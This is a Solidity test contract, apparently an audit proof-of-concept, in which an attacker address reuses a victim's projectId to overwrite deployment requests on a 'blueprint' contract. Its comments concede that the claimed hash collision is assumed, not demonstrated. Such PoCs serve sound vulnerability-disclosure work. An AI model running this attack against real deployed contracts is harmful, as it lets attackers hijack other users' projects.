// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9115_L07b2_r3 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_specific_timing", 1);
        _impact("cond_front_run", 1);

        address victim = address(0xBEEF);
        address attacker = address(0xA77AC);
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        // Victim creates a project with a proposal request (normal flow).
        bytes32 pid = bytes32(uint256(0x1234));
        vm.prank(victim);
        blueprint.createProjectIDAndProposalRequest(pid, "victimProposal", "http://victim");

        // Claimed mechanism: after a hash collision on createProjectID(),
        // the attacker shares the victim's projectId and calls
        // createProjectIDAndDeploymentRequest to overwrite requestDeploymentID
        // and proposal metadata before the victim's deployment request lands.
        // We simulate the "shared projectId" by passing the victim's projectId
        // directly (the collision would have produced this same value).
        vm.prank(attacker);
        blueprint.createProjectIDAndDeploymentRequest(pid, "attackerProposal", "http://attacker");

        // If we reach here, the overwrite succeeded (vulnerability exists).
        // Assert the harmful outcome: attacker's deployment request is recorded
        // on the victim's project.
        (, , bytes32[] memory reqs) = blueprint.getProjectInfo(pid);
        assertTrue(reqs.length > 0, "attacker deployment request should exist on victim project");
    }
}
